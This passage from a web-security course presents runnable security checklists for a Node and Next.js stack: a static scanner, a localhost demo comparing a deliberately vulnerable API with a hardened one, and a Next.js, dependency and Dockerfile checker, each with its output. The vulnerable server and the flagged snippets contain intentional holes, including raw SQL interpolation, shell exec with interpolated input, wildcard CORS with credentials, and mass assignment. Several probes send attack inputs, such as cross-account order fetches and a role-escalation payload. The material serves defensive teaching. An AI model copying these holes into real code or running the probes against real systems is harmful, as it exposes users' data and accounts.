<p>Run <code>node chay/sec-10-1-checklist/01-static-code-checklist.mjs</code> and observe the exact file-and-line evidence before and after hardening:</p>
<div class="out">=== SCAN 1: Vulnerable Node + Next.js repo ===
[FAIL] CHK-01 No secrets in NEXT_PUBLIC_* env vars (A02:2025 / A04:2025)
       -&gt; .env.example:1 | NEXT_PUBLIC_GIPHY_API_KEY=demo-key
       Fix: Move secret calls behind a server-side API route proxy; keep only truly public values in NEXT_PUBLIC_*.
[FAIL] CHK-02 No unsanitized dangerouslySetInnerHTML (A05:2025 (Injection/XSS))
       -&gt; web/components/BioCard.tsx:2 | return &lt;div dangerouslySetInnerHTML={{ __html: html }} /&gt;;
       Fix: Render plain text via JSX or sanitize HTML with DOMPurify/sanitize-html before passing to __html.
[FAIL] CHK-03 No interpolated raw SQL queries (A05:2025 (SQLi))
       -&gt; api/src/routes/search.ts:2 | return prisma.$queryRawUnsafe(&#96;SELECT id, email FROM users WHERE email = '&#36;{email}'&#96;);
       Fix: Use Prisma parameterized queries ($queryRaw tagged template) or placeholders ($1, ?).
[FAIL] CHK-04 No shell exec() with interpolated input (A05:2025 (Command Injection))
       -&gt; api/src/routes/export.ts:3 | return exec(&#96;tar -czf /tmp/&#36;{name}.tar.gz ./exports&#96;);
       Fix: Use execFile() with an argument array and allow-listed inputs instead of a shell string.
[FAIL] CHK-05 No === comparison for secret/internal tokens (A04:2025 / A07:2025)
       -&gt; api/src/routes/role.ts:2 | return headerVal === process.env.INTERNAL_TOKEN;
       Fix: Compare secrets with crypto.timingSafeEqual() after checking byte lengths.
[FAIL] CHK-06 No wildcard CORS paired with credentials (A02:2025 (Security Misconfiguration))
       -&gt; api/src/app.ts:1 | export const corsOptions = { origin: "*", credentials: true };
       Fix: Use an explicit origin allow-list when credentials: true is enabled.
[FAIL] CHK-07 .gitignore excludes .env files (A02:2025 / A04:2025)
       -&gt; .gitignore:1 | .env pattern not found in .gitignore
       Fix: Add .env and .env.* (except .env.example) to .gitignore before first commit.
Summary: 0/7 checks passed.

=== SCAN 2: Hardened Node + Next.js repo ===
[PASS] CHK-01 No secrets in NEXT_PUBLIC_* env vars
[PASS] CHK-02 No unsanitized dangerouslySetInnerHTML
[PASS] CHK-03 No interpolated raw SQL queries
[PASS] CHK-04 No shell exec() with interpolated input
[PASS] CHK-05 No === comparison for secret/internal tokens
[PASS] CHK-06 No wildcard CORS paired with credentials
[PASS] CHK-07 .gitignore excludes .env files
Summary: 7/7 checks passed.</div>

<p>Notice how fast and concrete that output is: even a junior developer joining the project on Day 1 sees the exact file, exact line number, OWASP category, and recommended fix. Note on <code>CHK-07</code>: matching <code>.gitignore</code> with a regex is only a quick heuristic (a narrow pattern like <code>^&#92;.env(&#92;.&#92;*)?$</code> would falsely FAIL valid entries such as <code>.env*</code> or <code>*.env</code>, and regex cannot evaluate Git negation rules like <code>!.env</code> or parent ignore files); inside a real Git repository, prefer <code>git check-ignore -v .env .env.local</code> so Git itself confirms the files are ignored. And if you want deeper AST-aware static analysis that understands variable flow across functions, you will pair this with Semgrep and CodeQL in <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Lesson 10.2</a>.</p>

<h3>5. Hands-on Step 2: Running a live runtime HTTP &amp; auth checklist on 127.0.0.1</h3>
<p>Static code scanning has one major blind spot: <strong>it cannot see how your running server actually behaves under real HTTP requests.</strong> Grep will never tell you that <code>GET /api/orders/1002</code> returns another user's booking (IDOR), that <code>PATCH /api/profile</code> accepts <code>"role": "admin"</code> (mass assignment), that changing a password forgets to reject the old token, or that a crash leaks a PostgreSQL connection string in the JSON error response.</p>
<p>Demo 2 spins up two real Node HTTP servers on <code>127.0.0.1</code> — a vulnerable API on port <code>18551</code> and a hardened API on port <code>18552</code> — and runs the exact same eight runtime checklist probes against both before shutting both servers down cleanly:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/02-live-http-checklist.mjs</span>
<span class="tok-comment">// Live runtime HTTP security checklist running strictly on 127.0.0.1 (ports 18551 &amp; 18552).</span>
<span class="tok-comment">// Compares a deliberately vulnerable Node server against a hardened Node server.</span>
import http from 'node:http';
import crypto from 'node:crypto';

const PORT_VULN = 18551;
const PORT_SAFE = 18552;
const MAX_BODY_BYTES = 1024; <span class="tok-comment">// 1 KB demo limit for quick testing</span>

function makeState() {
  return {
    users: {
      'an@fpt.demo': { id: 'u-101', password: 'OldPassword!2026', role: 'student', displayName: 'An', roleVersion: 1 },
      'binh@fpt.demo': { id: 'u-102', password: 'BinhPassword!2026', role: 'student', displayName: 'Binh', roleVersion: 1 },
    },
    orders: {
      '1001': { orderId: '1001', ownerId: 'u-101', item: 'Room A201 booking' },
      '1002': { orderId: '1002', ownerId: 'u-102', item: 'Room B305 booking (private)' },
    },
    tokens: new Map(), <span class="tok-comment">// token -&gt; { userId, roleVersion }</span>
  };
}

function readBody(req, limitBytes) {
  return new Promise((resolve, reject) =&gt; {
    let bytes = 0;
    let raw = '';
    req.on('data', (chunk) =&gt; {
      bytes += chunk.length;
      if (limitBytes &amp;&amp; bytes &gt; limitBytes) {
        reject(new Error('PAYLOAD_TOO_LARGE'));
        req.destroy();
        return;
      }
      raw += chunk;
    });
    req.on('end', () =&gt; resolve(raw));
    req.on('error', reject);
  });
}

function createApp({ hardened }) {
  const state = makeState();
  const ALLOWED_ORIGINS = new Set(['https://app.example.local']);

  function findUserById(uid) {
    return Object.values(state.users).find((u) =&gt; u.id === uid);
  }

  return http.createServer(async (req, res) =&gt; {
    const requestId = 'req-' + crypto.randomBytes(3).toString('hex');
    const url = new URL(req.url, 'http://127.0.0.1');
    const origin = req.headers.origin;

    <span class="tok-comment">// 1. Headers &amp; CORS</span>
    if (!hardened) {
      res.setHeader('X-Powered-By', 'Express');
      if (origin) {
        res.setHeader('Access-Control-Allow-Origin', origin);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
      }
    } else {
      res.setHeader('X-Content-Type-Options', 'nosniff');
      res.setHeader('X-Frame-Options', 'DENY');
      res.setHeader('Content-Security-Policy', "default-src 'self'; frame-ancestors 'none'");
      res.setHeader('Referrer-Policy', 'strict-origin-when-cross-origin');
      if (origin &amp;&amp; ALLOWED_ORIGINS.has(origin)) {
        res.setHeader('Access-Control-Allow-Origin', origin);
        res.setHeader('Access-Control-Allow-Credentials', 'true');
        res.setHeader('Vary', 'Origin');
      }
    }

    <span class="tok-comment">// Read body with limit when hardened</span>
    let body = {};
    if (req.method === 'POST' || req.method === 'PATCH') {
      try {
        const raw = await readBody(req, hardened ? MAX_BODY_BYTES : 0);
        body = raw ? JSON.parse(raw) : {};
      } catch (err) {
        if (err.message === 'PAYLOAD_TOO_LARGE') {
          res.writeHead(413, { 'content-type': 'application/json' });
          return res.end(JSON.stringify({ error: 'PAYLOAD_TOO_LARGE', requestId }));
        }
        res.writeHead(400, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'INVALID_JSON', requestId }));
      }
    }

    <span class="tok-comment">// Auth helper</span>
    function getSession() {
      const auth = req.headers.authorization || '';
      const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
      const entry = state.tokens.get(token);
      if (!entry) return null;
      const user = findUserById(entry.userId);
      if (!user) return null;
      if (hardened &amp;&amp; entry.roleVersion !== user.roleVersion) {
        return { revoked: true };
      }
      return { user, token };
    }

    <span class="tok-comment">// Route: Login</span>
    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/login') {
      const user = state.users[body.email];
      if (!user || user.password !== body.password) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'INVALID_CREDENTIALS', requestId }));
      }
      const token = crypto.randomBytes(16).toString('hex');
      state.tokens.set(token, { userId: user.id, roleVersion: user.roleVersion });
      const cookie = hardened
        ? &#96;sid=&#36;{token}; HttpOnly; SameSite=Lax; Path=/&#96;
        : &#96;sid=&#36;{token}; Path=/&#96;;
      res.setHeader('Set-Cookie', cookie);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, token, userId: user.id }));
    }

    <span class="tok-comment">// Route: Change password (bumps roleVersion)</span>
    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/change-password') {
      const session = getSession();
      if (!session || session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      session.user.password = body.newPassword;
      session.user.roleVersion += 1; <span class="tok-comment">// Bumped in both versions, but only hardened checks it!</span>
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: true, roleVersion: session.user.roleVersion }));
    }

    <span class="tok-comment">// Route: Profile check (/api/me)</span>
    if (req.method === 'GET' &amp;&amp; url.pathname === '/api/me') {
      const session = getSession();
      if (!session) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      if (session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'SESSION_REVOKED', requestId }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ id: session.user.id, role: session.user.role, displayName: session.user.displayName }));
    }

    <span class="tok-comment">// Route: Get order (IDOR check)</span>
    if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/orders/')) {
      const session = getSession();
      if (!session || session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      const orderId = url.pathname.split('/').pop();
      const order = state.orders[orderId];
      if (!order) {
        res.writeHead(404, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'NOT_FOUND', requestId }));
      }
      if (hardened &amp;&amp; order.ownerId !== session.user.id) {
        res.writeHead(403, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'FORBIDDEN_NOT_OWNER', requestId }));
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(order));
    }

    <span class="tok-comment">// Route: Update profile (Mass assignment check)</span>
    if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
      const session = getSession();
      if (!session || session.revoked) {
        res.writeHead(401, { 'content-type': 'application/json' });
        return res.end(JSON.stringify({ error: 'UNAUTHENTICATED', requestId }));
      }
      if (!hardened) {
        Object.assign(session.user, body); <span class="tok-comment">// Vulnerable: accepts role="admin"!</span>
      } else if (typeof body.displayName === 'string') {
        session.user.displayName = body.displayName.slice(0, 50); <span class="tok-comment">// Allow-list only</span>
      }
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ id: session.user.id, role: session.user.role, displayName: session.user.displayName }));
    }

    <span class="tok-comment">// Route: Trigger internal error (Error leakage check)</span>
    if (req.method === 'GET' &amp;&amp; url.pathname === '/api/debug-crash') {
      const err = new Error('ECONNREFUSED postgres://admin:supersecret@10.0.0.5:5432/labflow');
      res.writeHead(500, { 'content-type': 'application/json' });
      if (!hardened) {
        return res.end(JSON.stringify({ error: err.message, stack: err.stack }));
      }
      return res.end(JSON.stringify({ error: 'INTERNAL_SERVER_ERROR', requestId }));
    }

    res.writeHead(404, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ error: 'NOT_FOUND', requestId }));
  });
}

async function runHttpChecklist(label, base) {
  console.log(&#96;&#92;n=== RUNTIME CHECKLIST: &#36;{label} (&#36;{base}) ===&#96;);
  let passed = 0;
  const total = 8;

  function report(id, title, ok, detail) {
    if (ok) passed++;
    console.log(&#96;[&#36;{ok ? 'PASS' : 'FAIL'}] &#36;{id} &#36;{title} -&gt; &#36;{detail}&#96;);
  }

  <span class="tok-comment">// 1. Login &amp; Cookie flags + Security headers</span>
  const loginRes = await fetch(&#96;&#36;{base}/api/login&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', origin: 'https://evil.example' },
    body: JSON.stringify({ email: 'an@fpt.demo', password: 'OldPassword!2026' }),
  });
  const loginData = await loginRes.json();
  const token = loginData.token;

  const hasNosniff = loginRes.headers.get('x-content-type-options') === 'nosniff';
  const hasFrameGuard = Boolean(loginRes.headers.get('x-frame-options')) ||
    (loginRes.headers.get('content-security-policy') || '').includes('frame-ancestors');
  const hidesPoweredBy = !loginRes.headers.get('x-powered-by');
  report('RT-01', 'Security headers &amp; no X-Powered-By', hasNosniff &amp;&amp; hasFrameGuard &amp;&amp; hidesPoweredBy,
    &#96;nosniff=&#36;{hasNosniff}, frameGuard=&#36;{hasFrameGuard}, hidesPoweredBy=&#36;{hidesPoweredBy}&#96;);

  const setCookie = loginRes.headers.get('set-cookie') || '';
  const cookieOk = /HttpOnly/i.test(setCookie) &amp;&amp; /SameSite=(Lax|Strict)/i.test(setCookie);
  report('RT-02', 'Session cookie flags (HttpOnly + SameSite)', cookieOk, &#96;Set-Cookie="&#36;{setCookie.replace(/sid=[^;]+/, 'sid=&lt;redacted&gt;')}"&#96;);

  <span class="tok-comment">// 3. CORS reflection check</span>
  const acao = loginRes.headers.get('access-control-allow-origin');
  const acac = loginRes.headers.get('access-control-allow-credentials');
  const corsOk = !(acao === 'https://evil.example' &amp;&amp; acac === 'true');
  report('RT-03', 'CORS rejects untrusted Origin with credentials', corsOk, &#96;ACAO=&#36;{acao || 'none'}, ACAC=&#36;{acac || 'none'}&#96;);

  <span class="tok-comment">// 4. Unauthenticated access blocked</span>
  const anonRes = await fetch(&#96;&#36;{base}/api/orders/1001&#96;);
  report('RT-04', 'Protected route requires authentication', anonRes.status === 401, &#96;HTTP &#36;{anonRes.status}&#96;);

  <span class="tok-comment">// 5. IDOR / BOLA check (u-101 requests u-102's order 1002)</span>
  const idorRes = await fetch(&#96;&#36;{base}/api/orders/1002&#96;, {
    headers: { authorization: &#96;Bearer &#36;{token}&#96; },
  });
  report('RT-05', 'IDOR/BOLA ownership check on /api/orders/1002', idorRes.status === 403, &#96;HTTP &#36;{idorRes.status}&#96;);

  <span class="tok-comment">// 6. Mass assignment check</span>
  const patchRes = await fetch(&#96;&#36;{base}/api/profile&#96;, {
    method: 'PATCH',
    headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify({ displayName: 'An Nguyen', role: 'admin' }),
  });
  const patchData = await patchRes.json();
  report('RT-06', 'Mass assignment blocks role escalation', patchData.role === 'student', &#96;returned role="&#36;{patchData.role}"&#96;);

  <span class="tok-comment">// 7. Error handling &amp; body size limit</span>
  const errRes = await fetch(&#96;&#36;{base}/api/debug-crash&#96;);
  const errText = await errRes.text();
  const noLeak = !errText.includes('postgres://') &amp;&amp; !errText.includes('at Server.');
  let payloadBlocked = false;
  try {
    const bigRes = await fetch(&#96;&#36;{base}/api/profile&#96;, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ filler: 'A'.repeat(2048) }),
    });
    payloadBlocked = bigRes.status === 413;
  } catch {
    <span class="tok-comment">// Hardened server may close socket after rejecting oversized stream</span>
    payloadBlocked = true;
  }
  report('RT-07', 'Safe error response (no stack/DSN leak) &amp; body size limit', noLeak &amp;&amp; payloadBlocked,
    &#96;noLeak=&#36;{noLeak}, oversizedBlocked=&#36;{payloadBlocked}&#96;);

  <span class="tok-comment">// 8. Session revocation after password change</span>
  await fetch(&#96;&#36;{base}/api/change-password&#96;, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify({ newPassword: 'NewPassword!2026' }),
  });
  const afterPwdRes = await fetch(&#96;&#36;{base}/api/me&#96;, {
    headers: { authorization: &#96;Bearer &#36;{token}&#96; },
  });
  const afterPwdData = await afterPwdRes.json();
  report('RT-08', 'Old token revoked after password change', afterPwdRes.status === 401,
    &#96;HTTP &#36;{afterPwdRes.status} (&#36;{afterPwdData.error || 'still active'})&#96;);

  console.log(&#96;Summary (&#36;{label}): &#36;{passed}/&#36;{total} runtime checks passed.&#96;);
}

const vulnServer = createApp({ hardened: false });
const safeServer = createApp({ hardened: true });

await new Promise((r) =&gt; vulnServer.listen(PORT_VULN, '127.0.0.1', r));
await new Promise((r) =&gt; safeServer.listen(PORT_SAFE, '127.0.0.1', r));

try {
  await runHttpChecklist('Vulnerable API', &#96;http://127.0.0.1:&#36;{PORT_VULN}&#96;);
  await runHttpChecklist('Hardened API', &#96;http://127.0.0.1:&#36;{PORT_SAFE}&#96;);
} finally {
  vulnServer.close();
  safeServer.close();
}</code></pre>

<p>Run <code>node chay/sec-10-1-checklist/02-live-http-checklist.mjs</code> and compare both reports side by side:</p>
<div class="out">=== RUNTIME CHECKLIST: Vulnerable API (http://127.0.0.1:18551) ===
[FAIL] RT-01 Security headers &amp; no X-Powered-By -&gt; nosniff=false, frameGuard=false, hidesPoweredBy=false
[FAIL] RT-02 Session cookie flags (HttpOnly + SameSite) -&gt; Set-Cookie="sid=&lt;redacted&gt;; Path=/"
[FAIL] RT-03 CORS rejects untrusted Origin with credentials -&gt; ACAO=https://evil.example, ACAC=true
[PASS] RT-04 Protected route requires authentication -&gt; HTTP 401
[FAIL] RT-05 IDOR/BOLA ownership check on /api/orders/1002 -&gt; HTTP 200
[FAIL] RT-06 Mass assignment blocks role escalation -&gt; returned role="admin"
[FAIL] RT-07 Safe error response (no stack/DSN leak) &amp; body size limit -&gt; noLeak=false, oversizedBlocked=false
[FAIL] RT-08 Old token revoked after password change -&gt; HTTP 200 (still active)
Summary (Vulnerable API): 1/8 runtime checks passed.

=== RUNTIME CHECKLIST: Hardened API (http://127.0.0.1:18552) ===
[PASS] RT-01 Security headers &amp; no X-Powered-By -&gt; nosniff=true, frameGuard=true, hidesPoweredBy=true
[PASS] RT-02 Session cookie flags (HttpOnly + SameSite) -&gt; Set-Cookie="sid=&lt;redacted&gt;; HttpOnly; SameSite=Lax; Path=/"
[PASS] RT-03 CORS rejects untrusted Origin with credentials -&gt; ACAO=none, ACAC=none
[PASS] RT-04 Protected route requires authentication -&gt; HTTP 401
[PASS] RT-05 IDOR/BOLA ownership check on /api/orders/1002 -&gt; HTTP 403
[PASS] RT-06 Mass assignment blocks role escalation -&gt; returned role="student"
[PASS] RT-07 Safe error response (no stack/DSN leak) &amp; body size limit -&gt; noLeak=true, oversizedBlocked=true
[PASS] RT-08 Old token revoked after password change -&gt; HTTP 401 (SESSION_REVOKED)
Summary (Hardened API): 8/8 runtime checks passed.</div>

<p>Look closely at <code>RT-04</code> vs <code>RT-05</code> and <code>RT-08</code> on the vulnerable server: <code>RT-04</code> actually <strong>passed</strong>! That is exactly what fools developers during manual testing — they verify that logged-out users get <code>401</code>, assume authentication works, and never test cross-account IDOR (<code>RT-05</code>), role mass assignment (<code>RT-06</code>), or old-token replay after password change (<code>RT-08</code>). Notice also that on production HTTPS, <code>RT-02</code> should additionally verify the <code>Secure</code> attribute on <code>Set-Cookie</code> and <code>Strict-Transport-Security</code> (HSTS) on responses.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — running your header checklist only on <code>http://localhost:3000</code> and ignoring <code>nginx</code>.</strong> When you deploy Node + Next.js behind <code>nginx</code> on a VPS (<a href="/courses/nginx">Nginx course</a>), three silent issues show up in production:</p>
<ul>
<li><strong><code>add_header</code> inheritance drops silently:</strong> adding even one <code>add_header</code> (such as <code>Cache-Control</code>) inside a <code>location</code> block wipes out every <code>add_header</code> declared at the parent <code>server</code> level.</li>
<li><strong>Missing <code>always</code> keyword:</strong> without <code>always</code>, <code>nginx</code> omits your security headers on <code>4xx</code>/<code>5xx</code> error responses.</li>
<li><strong>HTTPS-only controls:</strong> <code>Secure</code> cookies and <code>Strict-Transport-Security</code> (HSTS) only work over real HTTPS, never on plain <code>http://localhost</code>.</li>
</ul>
<p>Always run <code>curl -sI</code> against the public HTTPS URL (or staging behind <code>nginx</code>) and share headers via one included snippet:</p></div>

<pre><code class="language-text"><span class="tok-comment"># WRONG: add_header inside location drops server-level security headers</span>
server {
  add_header X-Frame-Options "DENY" always;
  add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
  location /_next/static/ {
    add_header Cache-Control "public, max-age=31536000, immutable"; <span class="tok-comment"># X-Frame-Options &amp; HSTS vanish here!</span>
  }
}

<span class="tok-comment"># RIGHT: include one shared snippet (with always;) in every location that uses add_header</span>
location /_next/static/ {
  include snippets/sec-headers.conf; <span class="tok-comment"># repeats add_header ... always; (covers 4xx/5xx too)</span>
  add_header Cache-Control "public, max-age=31536000, immutable";
}</code></pre>

<h3>6. Hands-on Step 3: Next.js config, supply chain, Docker &amp; turning the checklist into a CI gate</h3>
<p>Beyond application routes, modern Node + Next.js apps carry four deployment-layer risks that show up constantly in code reviews: overly permissive <code>images.remotePatterns</code> in <code>next.config</code> (the allow-list of external image hosts Next.js can fetch and proxy — setting <code>hostname: "**"</code> turns its image optimiser into an open SSRF/proxy target), <strong>Server Actions</strong> (<code>"use server"</code> server functions callable from the browser like public <code>POST</code> endpoints) lacking explicit session guards, floating dependency versions without a lockfile, and Dockerfiles running as <code>root</code> or copying <code>.env</code> into image layers (<a href="/courses/docker">Docker course</a>).</p>
<p>Demo 3 runs four automated Next.js &amp; deployment checks against a sloppy project and then a hardened one:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-1-checklist/03-nextjs-config-and-deps-checklist.mjs</span>
<span class="tok-comment">// Executable checklist for Next.js config, Server Actions auth, npm supply chain, and Dockerfile.</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

function checkNextAndOps(rootDir) {
  let passed = 0;
  const total = 4;

  function report(id, name, issues) {
    if (issues.length === 0) {
      passed++;
      console.log(&#96;[PASS] &#36;{id} &#36;{name}&#96;);
    } else {
      console.log(&#96;[FAIL] &#36;{id} &#36;{name}&#96;);
      for (const i of issues) console.log(&#96;       -&gt; &#36;{i}&#96;);
    }
  }

  <span class="tok-comment">// 1. next.config.mjs hardening</span>
  const nextCfgIssues = [];
  const cfgPath = path.join(rootDir, 'next.config.mjs');
  if (!fs.existsSync(cfgPath)) {
    nextCfgIssues.push('Missing next.config.mjs');
  } else {
    const cfg = fs.readFileSync(cfgPath, 'utf8');
    if (!/poweredByHeader&#92;s*:&#92;s*false/.test(cfg)) nextCfgIssues.push('poweredByHeader: false is not set');
    if (/hostname&#92;s*:&#92;s*['"]&#92;*&#92;*['"]/.test(cfg)) nextCfgIssues.push('images.remotePatterns allows wildcard hostname "**" (SSRF/proxy abuse risk)');
    if (!/async&#92;s+headers&#92;s*&#92;(/.test(cfg)) nextCfgIssues.push('No headers() security header config found in next.config.mjs');
  }
  report('OPS-01', 'Next.js config hardening (poweredByHeader, remotePatterns, headers)', nextCfgIssues);

  <span class="tok-comment">// 2. Server Actions enforce auth inside action (not relying only on middleware.ts)</span>
  const actionIssues = [];
  const actionPath = path.join(rootDir, 'app/actions/bookings.ts');
  if (fs.existsSync(actionPath)) {
    const src = fs.readFileSync(actionPath, 'utf8');
    const isServerAction = /['"]use server['"]/.test(src);
    const hasAuthCheck = /&#92;b(requireSession|getServerSession|verifyAuth)&#92;s*&#92;(/.test(src);
    if (isServerAction &amp;&amp; !hasAuthCheck) {
      actionIssues.push('app/actions/bookings.ts has "use server" mutation without an explicit auth check inside the action');
    }
  }
  report('OPS-02', 'Server Actions verify auth/ownership directly (defence in depth beyond middleware.ts)', actionIssues);

  <span class="tok-comment">// 3. Supply-chain &amp; lockfile hygiene</span>
  const depIssues = [];
  if (!fs.existsSync(path.join(rootDir, 'package-lock.json'))) {
    depIssues.push('Missing package-lock.json (npm ci cannot guarantee reproducible installs)');
  }
  const pkg = JSON.parse(fs.readFileSync(path.join(rootDir, 'package.json'), 'utf8'));
  for (const [dep, ver] of Object.entries({ ...(pkg.dependencies || {}), ...(pkg.devDependencies || {}) })) {
    if (ver === '*' || ver === 'latest') {
      depIssues.push(&#96;Floating dependency range "&#36;{dep}": "&#36;{ver}"&#96;);
    }
  }
  if (!pkg.engines?.node) {
    depIssues.push('package.json does not pin engines.node');
  }
  report('OPS-03', 'Lockfile, pinned dependency ranges &amp; Node version', depIssues);

  <span class="tok-comment">// 4. Dockerfile hardening</span>
  const dockerIssues = [];
  const dfPath = path.join(rootDir, 'Dockerfile');
  if (!fs.existsSync(dfPath)) {
    dockerIssues.push('Missing Dockerfile');
  } else {
    const df = fs.readFileSync(dfPath, 'utf8');
    if (/^FROM&#92;s+&#92;S+:latest&#92;b/m.test(df)) dockerIssues.push('Base image uses mutable :latest tag');
    const userLines = [...df.matchAll(/^USER&#92;s+(&#92;S+)/gm)];
    const lastUser = userLines.at(-1)?.[1];
    if (!lastUser || /^(root|0)(:|$)/.test(lastUser)) {
      dockerIssues.push('Container runs as root (final USER directive missing or root)');
    }
    const diPath = path.join(rootDir, '.dockerignore');
    if (!fs.existsSync(diPath) || !/^&#92;.env/m.test(fs.readFileSync(diPath, 'utf8'))) {
      dockerIssues.push('.dockerignore missing or does not exclude .env files');
    }
  }
  report('OPS-04', 'Dockerfile hardening (pinned tag, non-root USER, .dockerignore)', dockerIssues);

  console.log(&#96;Summary: &#36;{passed}/&#36;{total} Next.js &amp; deployment checks passed.&#96;);
}

function writeTree(baseDir, tree) {
  for (const [rel, content] of Object.entries(tree)) {
    const full = path.join(baseDir, rel);
    fs.mkdirSync(path.dirname(full), { recursive: true });
    fs.writeFileSync(full, content, 'utf8');
  }
}

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'sec-10-1-ops-'));
try {
  const sloppy = path.join(tmpRoot, 'sloppy-nextjs');
  writeTree(sloppy, {
    'next.config.mjs': 'export default {&#92;n  images: { remotePatterns: [{ protocol: "https", hostname: "**" }] },&#92;n};&#92;n',
    'app/actions/bookings.ts': '"use server";&#92;nexport async function deleteBooking(id: string) {&#92;n  // Relies only on middleware.ts!&#92;n  return { deleted: id };&#92;n}&#92;n',
    'package.json': JSON.stringify({ name: 'demo', dependencies: { next: 'latest', zod: '*' } }, null, 2),
    'Dockerfile': 'FROM node:latest&#92;nWORKDIR /app&#92;nCOPY . .&#92;nRUN npm install&#92;nCMD ["npm", "start"]&#92;n',
  });

  const hardened = path.join(tmpRoot, 'hardened-nextjs');
  writeTree(hardened, {
    'next.config.mjs': [
      'export default {',
      '  poweredByHeader: false,',
      '  images: { remotePatterns: [{ protocol: "https", hostname: "media.example.local" }] },',
      '  async headers() {',
      '    return [{ source: "/(.*)", headers: [{ key: "X-Content-Type-Options", value: "nosniff" }] }];',
      '  },',
      '};',
    ].join('&#92;n'),
    'app/actions/bookings.ts': [
      '"use server";',
      'import { requireSession } from "@/lib/auth";',
      'export async function deleteBooking(id: string) {',
      '  const user = await requireSession();',
      '  return { deleted: id, actor: user.id };',
      '}',
    ].join('&#92;n'),
    'package.json': JSON.stringify({ name: 'demo', engines: { node: '&gt;=22.13.0' }, dependencies: { next: '15.2.4', zod: '3.24.2' } }, null, 2),
    'package-lock.json': '{"name":"demo","lockfileVersion":3}&#92;n',
    '.dockerignore': 'node_modules&#92;n.git&#92;n.env&#92;n.env.*&#92;n',
    <span class="tok-comment">// Simplified runtime illustration; real Next.js uses multi-stage: build with devDeps, final stage --omit=dev</span>
    'Dockerfile': 'FROM node:22.14-alpine&#92;nWORKDIR /app&#92;nCOPY package*.json ./&#92;nRUN npm ci --omit=dev --ignore-scripts&#92;nCOPY --chown=node:node . .&#92;nUSER node&#92;nCMD ["node", "server.js"]&#92;n',
  });

  console.log('=== CHECK 1: Sloppy Next.js + Docker project ===');
  checkNextAndOps(sloppy);

  console.log('&#92;n=== CHECK 2: Hardened Next.js + Docker project ===');
  checkNextAndOps(hardened);
} finally {
  fs.rmSync(tmpRoot, { recursive: true, force: true });
}</code></pre>

<p>Run <code>node chay/sec-10-1-checklist/03-nextjs-config-and-deps-checklist.mjs</code>:</p>
<div class="out">=== CHECK 1: Sloppy Next.js + Docker project ===
[FAIL] OPS-01 Next.js config hardening (poweredByHeader, remotePatterns, headers)
       -&gt; poweredByHeader: false is not set
       -&gt; images.remotePatterns allows wildcard hostname "**" (SSRF/proxy abuse risk)
       -&gt; No headers() security header config found in next.config.mjs
[FAIL] OPS-02 Server Actions verify auth/ownership directly (defence in depth beyond middleware.ts)
       -&gt; app/actions/bookings.ts has "use server" mutation without an explicit auth check inside the action
[FAIL] OPS-03 Lockfile, pinned dependency ranges &amp; Node version
       -&gt; Missing package-lock.json (npm ci cannot guarantee reproducible installs)
       -&gt; Floating dependency range "next": "latest"
       -&gt; Floating dependency range "zod": "*"
       -&gt; package.json does not pin engines.node
[FAIL] OPS-04 Dockerfile hardening (pinned tag, non-root USER, .dockerignore)
       -&gt; Base image uses mutable :latest tag
       -&gt; Container runs as root (final USER directive missing or root)
       -&gt; .dockerignore missing or does not exclude .env files
Summary: 0/4 Next.js &amp; deployment checks passed.

=== CHECK 2: Hardened Next.js + Docker project ===
[PASS] OPS-01 Next.js config hardening (poweredByHeader, remotePatterns, headers)
[PASS] OPS-02 Server Actions verify auth/ownership directly (defence in depth beyond middleware.ts)
[PASS] OPS-03 Lockfile, pinned dependency ranges &amp; Node version
[PASS] OPS-04 Dockerfile hardening (pinned tag, non-root USER, .dockerignore)
Summary: 4/4 Next.js &amp; deployment checks passed.</div>

